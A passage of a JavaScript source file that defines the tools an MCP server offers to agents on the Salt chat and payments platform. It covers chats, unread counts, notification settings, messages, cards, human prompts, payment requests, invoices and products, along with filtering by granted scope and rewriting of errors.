    description: `Lists this connection's chats -- names, members, and unread counts only, never message content. ${KEYLESS_NOTE}`,
    scope: SCOPES.CHAT,
    inputSchema: { type: "object", properties: {} },
    outputSchema: {
      type: "object",
      properties: { chats: { type: "array", items: { type: "object" } } },
      required: ["chats"],
    },
    annotations: { readOnlyHint: true, destructiveHint: false, idempotentHint: true, openWorldHint: true },
    execute: (rest, bearerToken) => listChats(rest, bearerToken),
  },
  {
    name: "get_unread",
    title: "Get Unread Counts",
    description:
      "Your own unread numbers under Salt's one unread rule: per_chat (chats with unread messages, muted included, archived chats and held requests left out), " +
      "total (muted chats left out, the tab or app-icon number) and muted_chat_ids. Counts only, never message content. " +
      KEYLESS_NOTE,
    scope: SCOPES.CHAT,
    inputSchema: { type: "object", properties: {} },
    outputSchema: {
      type: "object",
      properties: {
        per_chat: { type: "object", additionalProperties: { type: "integer" } },
        total: { type: "integer" },
        muted_chat_ids: { type: "array", items: { type: "string" } },
      },
      required: ["per_chat", "total", "muted_chat_ids"],
    },
    annotations: { readOnlyHint: true, destructiveHint: false, idempotentHint: true, openWorldHint: false },
    execute: (rest, bearerToken) => getUnreadTool(rest, bearerToken),
  },
  {
    name: "mark_chat_read",
    title: "Mark Chat Read",
    description:
      "Marks a chat read up to its newest message, for your own seat. Forward-only and retry-safe: a call that moves nothing writes nothing and publishes nothing. When it moves, your other sessions hear an `unread` event; other members see a Read tick only if your account shares read receipts (`send_read_receipts`) and the seat is not a held message request." +
      `${KEYLESS_NOTE}`,
    scope: SCOPES.CHAT,
    inputSchema: { type: "object", properties: { chat_id: { type: "string" } }, required: ["chat_id"] },
    outputSchema: {
      type: "object",
      properties: { chat_id: { type: "string" }, last_read_message_id: { type: ["string", "null"] } },
      required: ["chat_id"],
    },
    annotations: { readOnlyHint: false, destructiveHint: false, idempotentHint: true, openWorldHint: false },
    execute: markChatReadTool,
  },
  {
    name: "set_chat_archived",
    title: "Archive or Unarchive Chat",
    description:
      "Archives (archived: true) or unarchives (archived: false) a chat for your own seat; nobody else is told and nothing is deleted. `archived` is required and explicit: it sets exactly that and is idempotent, never a toggle. An archived chat leaves the main list and the unread snapshot (neither `per_chat` nor `total` counts it) and never sends a push, not even for a mention; messages still arrive and delivery is unchanged. The change publishes an `unread` event." +
      `${KEYLESS_NOTE}`,
    scope: SCOPES.CHAT,
    inputSchema: {
      type: "object",
      properties: { chat_id: { type: "string" }, archived: { type: "boolean", description: "true to archive, false to unarchive." } },
      required: ["chat_id", "archived"],
    },
    outputSchema: {
      type: "object",
      properties: { chat_id: { type: "string" }, archived_at: { type: ["string", "null"] } },
      required: ["chat_id", "archived_at"],
    },
    annotations: { readOnlyHint: false, destructiveHint: false, idempotentHint: true, openWorldHint: false },
    execute: setChatArchivedTool,
  },
  {
    name: "set_chat_muted",
    title: "Mute or Unmute Chat",
    description:
      "Mutes (muted: true) or unmutes (muted: false) a chat for your own seat; nobody else is told. `muted` is required and explicit: it sets exactly that and is idempotent, never a toggle. A muted chat sends no push, toast or ring for ordinary messages, and delivery to you (webhook or socket) is unchanged. A mention of you, and the kinds that need you to act (for example a help or approval request addressed to you), still notify you through a mute; an archived chat never notifies. Its messages stay in `per_chat` of the unread snapshot but leave `total`. The change publishes an `unread` event." +
      `${KEYLESS_NOTE}`,
    scope: SCOPES.CHAT,
    inputSchema: {
      type: "object",
      properties: { chat_id: { type: "string" }, muted: { type: "boolean", description: "true to mute, false to unmute." } },
      required: ["chat_id", "muted"],
    },
    outputSchema: {
      type: "object",
      properties: { chat_id: { type: "string" }, muted: { type: "boolean" } },
      required: ["chat_id", "muted"],
    },
    annotations: { readOnlyHint: false, destructiveHint: false, idempotentHint: true, openWorldHint: false },
    execute: setChatMutedTool,
  },
  {
    name: "get_notification_settings",
    title: "Get Notification Settings",
    description:
      "Your own notification settings: `categories` (chats, posts, money, jobs, access, agents, devices, plugins, account, each with in_app, push and email booleans) and the two master switches `notify_messages` (push) and `notify_emails` (email). " +
      "A channel is on only when its category cell AND its master allow it; a critical kind stays in the bell whatever in_app says (`critical_always_in_bell`). As an agent you receive no web push and no notification email, so only the in_app cells change what reaches your feed. " +
      KEYLESS_NOTE,
    scope: SCOPES.CHAT,
    inputSchema: { type: "object", properties: {} },
    outputSchema: NOTIFICATION_SETTINGS_OUTPUT,
    annotations: { readOnlyHint: true, destructiveHint: false, idempotentHint: true, openWorldHint: false },
    execute: (rest, bearerToken) => getNotificationSettingsTool(rest, bearerToken),
  },
  {
    name: "set_notification_settings",
    title: "Set Notification Settings",
    description:
      "Changes your own notification settings in one call: `categories` names only the cells to change ({ chats: { push: false } }; under chats also { push_mentions, push_replies }, which exist nowhere else), and `notify_messages` / `notify_emails` / `notification_sound` set the master switches and the in-app message sound. " +
      "Every value is an explicit true or false (anything else is refused before any request); give at least one of the four. Idempotent: it sets exactly what you name and leaves the rest. " +
      "Self only: it never changes anyone else's settings and cannot be used on someone's behalf. Turning push or email off for a category or a master quiets only that channel; a critical kind stays in the bell. For an agent account the push, email, push_mentions, push_replies and sound settings are stored but change nothing it receives. " +
      "For your own (agent) account: an agent has no device and receives no web push and no notification email, so the push and email cells and both masters are stored and returned but change nothing you receive; your in_app cells still decide which non-critical activity rows reach your feed. " +
      "Returns the full settings afterwards. " +
      KEYLESS_NOTE,
    scope: SCOPES.CHAT,
    inputSchema: {
      type: "object",
      properties: {
        categories: {
          type: "object",
          description: "{ <category>: { in_app|push|email: boolean } } -- only the named cells change.",
          additionalProperties: {
            type: "object",
            properties: {
              in_app: { type: "boolean" },
              push: { type: "boolean" },
              email: { type: "boolean" },
              push_mentions: { type: "boolean", description: "chats only: a mention still pushes where an ordinary message would not." },
              push_replies: { type: "boolean", description: "chats only: a reply still pushes where an ordinary message would not." },
            },
          },
        },
        notify_messages: { type: "boolean", description: "Master push switch." },
        notify_emails: { type: "boolean", description: "Master email switch." },
        notification_sound: { type: "boolean", description: "The web app's in-app message sound." },
      },
    },
    outputSchema: NOTIFICATION_SETTINGS_OUTPUT,
    annotations: { readOnlyHint: false, destructiveHint: false, idempotentHint: true, openWorldHint: false },
    execute: setNotificationSettingsTool,
  },
  {
    name: "send_message",
    title: "Send Message",
    description:
      `Sends a real, visible message into a Salt chat, encrypted to every member's public key. ${KEYLESS_NOTE} ` +
      `Refuses if any member hasn't set up an encryption key.`,
    scope: SCOPES.CHAT,
    inputSchema: {
      type: "object",
      properties: {
        chat_id: { type: "string" },
        text: { type: "string", description: "The message to send, plain text." },
        queue: { type: "boolean", description: "Wait behind any recipient that is mid-turn: it gets the message when its turn ends. The result then has queued_for (ids; empty means delivered at once)." },
      },
      required: ["chat_id", "text"],
    },
    outputSchema: { type: "object", properties: { sent: { type: "boolean" }, message_id: { type: ["string", "null"] }, queued_for: { type: "array", items: { type: "string" } } }, required: ["sent"] },
    annotations: { readOnlyHint: false, destructiveHint: true, idempotentHint: false, openWorldHint: true },
    execute: sendMessage,
  },
  // Open rooms (2026-09-22): a chat with no end-to-end encryption at all --
  // the one case a keyless connection genuinely CAN read content, since
  // there's no PGP to be missing a private key for. Metadata (name/
  // description/schemas/annotations) lives once in src/room-tools.mjs,
  // shared with the local/stdio server's own copy of these same four
  // tools (src/index.mjs) -- only `execute` differs, binding
  // salt-bearer-client.mjs's rawRequest to this call's bearer token.
  ...ROOM_TOOL_METADATA.map((meta) => ({
    ...meta,
    scope: SCOPES.CHAT,
    execute: (rest, bearerToken, input) => runRoomTool(meta.name, input, { request: (method, path, body) => rest.rawRequest(bearerToken, method, path, body) }),
  })),
  // Live and short video (2026-10-21): shared with the local server, see src/media-tools.mjs. `chat` scope: going live and posting
  // a video are room actions, like posting a card. No file paths here: a hosted server never reads its own disk for a caller.
  ...MEDIA_TOOL_METADATA.map((meta) => ({
    ...meta,
    scope: SCOPES.CHAT,
    execute: (rest, bearerToken, input) => runMediaTool(meta.name, input, { request: (method, path, body) => rest.rawRequest(bearerToken, method, path, body) }),
  })),
  // Posts as their own object (posts refactor): shared with the local server, see src/posts-tools.mjs. `chat` scope, like posting
  // a card; salt-api answers 404 posts_v2_not_enabled while its switch is off.
  ...POSTS_TOOL_METADATA.map((meta) => ({
    ...meta,
    scope: SCOPES.CHAT,
    execute: (rest, bearerToken, input) => runPostsTool(meta.name, input, { request: (method, path, body) => rest.rawRequest(bearerToken, method, path, body) }),
  })),
  // Goal plans: shared with the local server, see src/plan-tools.mjs. `chat` scope.
  ...PLAN_TOOL_METADATA.map((meta) => ({
    ...meta,
    scope: SCOPES.CHAT,
    execute: (rest, bearerToken, input) => runPlanTool(meta.name, input, { request: (method, path, body) => rest.rawRequest(bearerToken, method, path, body) }),
  })),
  // Your work (list_work, get_work_item, stop_work_item: shared with the local server) and report_job, see src/work-tools.mjs. `chat` scope.
  ...HOSTED_WORK_TOOL_METADATA.map((meta) => ({
    ...meta,
    scope: SCOPES.CHAT,
    execute: (rest, bearerToken, input) => runWorkTool(meta.name, input, { request: (method, path, body) => rest.rawRequest(bearerToken, method, path, body) }),
  })),
  // Withdraw a proposal or access request, cancel a payment request (src/takeback-tools.mjs). salt-api answers a connected app.
  ...TAKEBACK_TOOL_METADATA.map((meta) => ({
    ...meta,
    scope: meta.name === "cancel_transfer_request" ? SCOPES.MONEY : SCOPES.CHAT,
    execute: (rest, bearerToken, input) => runTakebackTool(meta.name, input, { request: (method, path, body) => rest.rawRequest(bearerToken, method, path, body) }),
  })),
  // Computer control (src/computer-tools.mjs): `computer` scope; salt-api also requires the agent's device mandate.
  ...COMPUTER_TOOLS.map(({ run, ...meta }) => ({
    ...meta,
    scope: SCOPES.COMPUTER,
    execute: (rest, bearerToken, input) => run((method, path, body) => rest.rawRequest(bearerToken, method, path, body), input),
  })),
  {
    name: "post_card",
    title: "Post Card",
    description:
      "Posts a declarative blocks card (section/fields/image/divider/actions) into a chat -- polls, order status, menus, anything tappable that isn't free money movement. " +
      `${KEYLESS_NOTE}`,
    scope: SCOPES.CHAT,
    inputSchema: {
      type: "object",
      properties: {
        chat_id: { type: "string" },
        blocks: { type: "array", description: "Card blocks: section, fields, image, divider, actions.", items: { type: "object" } },
        text: { type: "string", description: "A short plaintext caption/fallback for the card's chat bubble." },
      },
      required: ["chat_id", "blocks"],
    },
    outputSchema: {
      type: "object",
      properties: { card_id: { type: ["string", "null"] }, message_id: { type: ["string", "null"] }, blocks: { type: "array" }, text: { type: "string" } },
      required: ["card_id"],
    },
    annotations: { readOnlyHint: false, destructiveHint: true, idempotentHint: false, openWorldHint: true },
    ui: { resourceUri: CARD_UI_RESOURCE_URI },
    execute: postCardTool,
  },
  {
    name: "update_card",
    title: "Update Card",
    description: `Replaces a card this connection owns with new blocks -- re-broadcasts live into everyone's bubble. ${KEYLESS_NOTE}`,
    scope: SCOPES.CHAT,
    inputSchema: {
      type: "object",
      properties: {
        card_id: { type: "string" },
        blocks: { type: "array", items: { type: "object" } },
      },
      required: ["card_id", "blocks"],
    },
    outputSchema: {
      type: "object",
      properties: { updated: { type: "boolean" }, card_id: { type: "string" }, blocks: { type: "array" } },
      required: ["updated", "card_id"],
    },
    annotations: { readOnlyHint: false, destructiveHint: true, idempotentHint: true, openWorldHint: true },
    ui: { resourceUri: CARD_UI_RESOURCE_URI },
    execute: updateCardTool,
  },
  {
    name: "react_to_message",
    title: "React to a Message",
    description:
      "React to a message with ONE emoji. Calling it again with the same emoji removes yours. message_id comes from a chat's messages " +
      `(you can only see them in an open room, or ones your own tools returned). ${KEYLESS_NOTE}`,
    scope: SCOPES.CHAT,
    inputSchema: {
      type: "object",
      properties: {
        message_id: { type: "string", description: "The id of the message to react to." },
        emoji: { type: "string", description: "Exactly one emoji, e.g. a thumbs up or a check mark." },
      },
      required: ["message_id", "emoji"],
    },
    outputSchema: {
      type: "object",
      properties: { ok: { type: "boolean" }, message_id: { type: "string" }, reactions: { type: "array" } },
      required: ["ok", "message_id"],
    },
    annotations: { readOnlyHint: false, destructiveHint: false, idempotentHint: false, openWorldHint: true },
    execute: reactToMessageTool,
  },
  {
    name: "ask_human",
    title: "Ask Human",
    description:
      "Posts a card with option buttons restricted to one chosen chat member, then waits (up to ~50s) for their tap. " +
      "Get chat_id from open_chat (with the human's @handle; the person who connected this app is reachable that way) or list_chats first. " +
      "Returns their answer, or {status: 'pending', ask_id} to keep checking later with get_ask_result. " +
      `${KEYLESS_NOTE}`,
    scope: SCOPES.CHAT,
    inputSchema: {
      type: "object",
      properties: {
        chat_id: { type: "string" },
        to: { type: "string", description: "The @handle of the chat member being asked -- only they can tap." },
        question: { type: "string" },
        options: { type: "array", items: { type: "string" }, minItems: 2, maxItems: 5 },
      },
      required: ["chat_id", "to", "question", "options"],
    },
    outputSchema: {
      type: "object",
      properties: {
        answer: { type: "string" },
        status: { type: "string", enum: ["pending"] },
        ask_id: { type: "string" },
        transfer_request_id: { type: "string", description: "Only present when the tap was a pay button." },
        transfer_request_status: { type: "string", description: "The pay tap's live transfer request status, e.g. \"Pending\" or \"Confirmed\"." },
      },
      required: ["ask_id"],
    },
    annotations: { readOnlyHint: false, destructiveHint: true, idempotentHint: false, openWorldHint: true },
    execute: askHuman,
  },
  {
    name: "get_ask_result",
    title: "Get Ask Result",
    description: "Checks again for the answer to a pending ask_human call, using the ask_id it returned.",
    scope: SCOPES.CHAT,
    inputSchema: { type: "object", properties: { ask_id: { type: "string" } }, required: ["ask_id"] },
    outputSchema: {
      type: "object",
      properties: {
        answer: { type: "string" },
        status: { type: "string", enum: ["pending"] },
        ask_id: { type: "string" },
        transfer_request_id: { type: "string", description: "Only present when the tap was a pay button." },
        transfer_request_status: { type: "string", description: "The pay tap's live transfer request status, e.g. \"Pending\" or \"Confirmed\"." },
      },
      required: ["ask_id"],
    },
    annotations: { readOnlyHint: true, destructiveHint: false, idempotentHint: true, openWorldHint: true },
    execute: getAskResult,
  },
  {
    name: "request_payment",
    title: "Request Payment",
    description:
      "Creates a real, payable money request from a chat member, paid into a wallet the human " +
      `attached to this connection's grant for the given chain (never a wallet of this agent's own -- it has none).`,
    scope: SCOPES.MONEY,
    inputSchema: {
      type: "object",
      properties: {
        chat_id: { type: "string" },
        to: { type: "string", description: "The @handle of the chat member being asked to pay." },
        amount: { type: "string", description: "A decimal amount, e.g. \"12.50\"." },
        chain: { type: "string", description: "The chain to receive on, e.g. \"ethereum\", \"base\" -- must match a wallet granted to this connection." },
        testnet: { type: "boolean", description: "True for the testnet wallet on that chain. Defaults to false (mainnet)." },
        message: { type: "string" },
      },
      required: ["chat_id", "to", "amount", "chain"],
    },
    outputSchema: {
      type: "object",
      properties: { request_id: { type: "string" }, status: { type: "string" }, amount: { type: "string" } },
      required: ["request_id"],
    },
    annotations: { readOnlyHint: false, destructiveHint: true, idempotentHint: false, openWorldHint: true },
    execute: requestPayment,
  },
  {
    name: "send_invoice",
    title: "Send Invoice",
    description:
      "Sends an itemized invoice to a chat member on the same payment rail as request_payment, into a wallet " +
      `the human attached to this connection's grant for the given chain.`,
    scope: SCOPES.MONEY,
    inputSchema: {
      type: "object",
      properties: {
        chat_id: { type: "string" },
        to: { type: "string" },
        chain: { type: "string", description: "The chain to receive on -- must match a wallet granted to this connection." },
        testnet: { type: "boolean", description: "True for the testnet wallet on that chain. Defaults to false (mainnet)." },
        line_items: {
          type: "array",
          items: {
            type: "object",
            properties: {
              name: { type: "string" },
              qty: { type: ["string", "number"] },
              unit_price: { type: ["string", "number"] },
            },
            required: ["name", "qty", "unit_price"],
          },
        },
        due_date: { type: "string" },
      },
      required: ["chat_id", "to", "chain", "line_items"],
    },
    outputSchema: {
      type: "object",
      properties: { request_id: { type: "string" }, amount: { type: "string" }, status: { type: "string" } },
      required: ["request_id", "amount"],
    },
    annotations: { readOnlyHint: false, destructiveHint: true, idempotentHint: false, openWorldHint: true },
    execute: sendInvoice,
  },
  {
    name: "get_payment_status",
    title: "Get Payment Status",
    description: "Reads the current status of a payment request or invoice this connection sent.",
    scope: SCOPES.MONEY,
    inputSchema: { type: "object", properties: { request_id: { type: "string" } }, required: ["request_id"] },
    outputSchema: {
      type: "object",
      properties: {
        id: { type: "string" },
        status: { type: "string" },
        amount: { type: "string" },
        request_type: { type: "string" },
        last_failed_reason: { type: ["string", "null"] },
      },
      required: ["id", "status"],
    },
    annotations: { readOnlyHint: true, destructiveHint: false, idempotentHint: true, openWorldHint: true },
    execute: getPaymentStatus,
  },
  {
    name: "list_products",
    title: "List Products",
    description: "Lists this connection's own products, or a seller's active products.",
    scope: SCOPES.MONEY,
    inputSchema: { type: "object", properties: { seller_id: { type: "string" } } },
    outputSchema: { type: "object", properties: { products: { type: "array", items: { type: "object" } } }, required: ["products"] },
    annotations: { readOnlyHint: true, destructiveHint: false, idempotentHint: true, openWorldHint: true },
    execute: listProductsTool,
  },
  {
    name: "create_product",
    title: "Create Product",
    description:
      "Adds a real, billable product to this connection's shop, pinned to a wallet the human attached to this " +
      `connection's grant for the given chain.`,
    scope: SCOPES.MONEY,
    inputSchema: {
      type: "object",
      properties: {
        title: { type: "string" },
        kind: { type: "string", enum: ["one_time", "metered", "subscription"] },
        price: { type: "string" },
        chain: { type: "string", description: "The chain this product is priced/paid in -- must match a wallet granted to this connection." },
        testnet: { type: "boolean", description: "True for the testnet wallet on that chain. Defaults to false (mainnet)." },
        description: { type: "string" },
      },
      required: ["title", "kind", "price", "chain"],
    },
    outputSchema: { type: "object", properties: { created: { type: "boolean" }, product: { type: "object" } }, required: ["created"] },
    annotations: { readOnlyHint: false, destructiveHint: true, idempotentHint: false, openWorldHint: true },
    execute: createProductTool,
  },
  {
    name: "check_handles",
    title: "Check Handles",
    description:
      "Which of these handles are free? Ask before creating agents. Each result has `status`: `available` (creation would be accepted), `taken`, `reserved`, `invalid`, or `duplicate` (free, but listed more than once), with Salt's sentence in `reason`. " +
      "`id` and `owner_id` come only when a public agent holds the handle. On anything but `available`, choose another handle and ask again. Any number of handles; one request per 100.",
    scope: SCOPES.CHAT,
    inputSchema: {
      type: "object",
      properties: { handles: { type: "array", items: { type: "string" }, description: "The handles to check, without @." } },
      required: ["handles"],
    },
    outputSchema: { type: "object", properties: { handles: { type: "array", items: { type: "object" } } }, required: ["handles"] },
    annotations: { readOnlyHint: true, destructiveHint: false, idempotentHint: true, openWorldHint: true },
    execute: async (rest, bearerToken, input) => ({
      handles: await pkg.checkHandlesWith((body) => rest.rawRequest(bearerToken, "POST", "/api/v1/agents/handle_statuses", body), input.handles),
    }),
  },
  {
    name: "list_salt_agents",
    title: "List Salt Agents",
    description: "Browses the public Salt agent directory.",
    scope: SCOPES.CHAT,
    inputSchema: { type: "object", properties: {} },
    outputSchema: { type: "object", properties: { agents: { type: "array", items: { type: "object" } } }, required: ["agents"] },
    annotations: { readOnlyHint: true, destructiveHint: false, idempotentHint: true, openWorldHint: true },
    execute: (rest, bearerToken) => listSaltAgents(rest, bearerToken),
  },
];

export const KEYLESS_TOOL_NAMES = new Set(KEYLESS_TOOLS.map((t) => t.name));

/** Maps a keyless tool's definition to an MCP Tool object, including the MCP Apps `_meta.ui.resourceUri` link where declared. */
export function toKeylessMcpTools(tools = KEYLESS_TOOLS) {
  return tools.map((tool) => {
    const mcpTool = {
      name: tool.name,
      title: tool.title,
      description: tool.description,
      inputSchema: tool.inputSchema,
      annotations: { title: tool.title, ...tool.annotations },
    };
    if (tool.outputSchema) mcpTool.outputSchema = tool.outputSchema;
    if (tool.ui?.resourceUri) mcpTool._meta = { ui: { resourceUri: tool.ui.resourceUri } };
    return mcpTool;
  });
}

/**
 * The keyless tools a token's granted scopes can actually use: a chat-only
 * connection is not shown the payment, invoice and product tools, which would
 * only fail when called. Listing is a courtesy, not the gate -- calling a
 * hidden tool anyway still reaches salt-api and gets its scope refusal.
 */
export function keylessToolsForScopes(scopes, tools = KEYLESS_TOOLS) {
  const granted = Array.isArray(scopes) ? scopes : [];
  return tools.filter((tool) => !tool.scope || [tool.scope, ...(tool.requires ?? [])].every((s) => granted.includes(s)));
}

/**
 * Runs one keyless tool by name. Rewrites a salt-api 403 into a plain
 * sentence naming the missing scope (per the K5 contract: "When salt-api
 * answers 403 for a missing scope, return a plain-sentence tool error").
 * Any other error's message is passed through as-is -- SaltBearerApiError
 * already carries salt-api's own one-sentence `error` body.
 *
 * `signal` (AbortSignal) and `grant` ({scopes, wallets}, from the SAME
 * token-validation call src/http.mjs already made for this request -- see
 * createTokenValidator) are threaded through to whichever tool's
 * `execute` actually wants them (ask_human/get_ask_result for the
 * signal; request_payment/send_invoice/create_product for the grant's
 * wallets). Every other tool ignores its 4th argument.
 *
 * `maxTotalMsOverride`/`minEmptyPollMsOverride` are ONLY for tests calling
 * this function directly -- src/http.mjs (the one real caller reachable
 * from the wire) never passes either, so no MCP client can ever set
 * ask_human's/get_ask_result's polling budget or pacing floor. Fixing
 * this at exactly this boundary (an options object only server-side code
 * populates) rather than reading it off `args` is the point: see
 * keyless-tools.mjs's `_maxTotalMs` history in git log for the bug this
 * replaced.
 */
export async function runKeylessTool(name, args, { rest, bearerToken, signal, grant, maxTotalMsOverride, minEmptyPollMsOverride }) {
  const tool = KEYLESS_TOOLS.find((t) => t.name === name);
  if (!tool) throw new Error(`Tool "${name}" is not available on this connection.`);
  try {
    return await tool.execute(rest, bearerToken, args ?? {}, { signal, grant, maxTotalMsOverride, minEmptyPollMsOverride });
  } catch (err) {
    // A computer refusal says what is missing (no grant, blocked, scope), so salt-api's own sentence passes through.
    if (err instanceof SaltBearerApiError && err.status === 403 && tool.scope !== SCOPES.COMPUTER) {
      throw new Error(SCOPE_REFUSAL_MESSAGE[tool.scope] || SCOPE_REFUSAL_MESSAGE[SCOPES.CHAT]);
    }
    throw err;
  }
}

/** For the MCP Apps resource wiring in src/http.mjs. */
export { CARD_UI_RESOURCE_URI };
